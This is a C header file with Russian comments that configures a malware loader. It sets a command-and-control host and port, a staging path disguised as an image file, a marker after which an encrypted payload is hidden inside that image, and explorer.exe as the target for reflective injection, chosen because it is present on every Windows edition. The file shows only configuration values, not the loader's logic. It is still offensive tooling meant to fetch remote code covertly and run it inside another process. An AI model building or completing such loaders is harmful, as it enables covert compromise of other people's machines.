#pragma once
#include <windows.h>
#include <winhttp.h>

// ---------------------------------------------------------------------------
// Статическая конфигурация лоадера. Все значения заданы здесь явно.
// ---------------------------------------------------------------------------

// C2 (совпадает с listener'ом в server2: 192.168.0.104:8443 https)
static const wchar_t* C2_HOST     = L"192.168.0.104";
static const INTERNET_PORT C2_PORT = 8443;

// Эндпоинт стейджинга на сервере (server2: mux.HandleFunc("/img/logo.jpg", stage.Handler))
static const wchar_t* STAGE_PATH   = L"/img/logo.jpg";

// Маркер в картинке, после которого лежит base64-JSON {key,iv,blob}
static const char* PAYLOAD_MARKER  = "<<PAYLOAD>>";

// Целевой процесс для reflective-инъекции.
// RuntimeBroker.exe есть не на всех редакциях Windows, explorer.exe — всегда.
static const wchar_t* TARGET_PROCESS = L"explorer.exe";
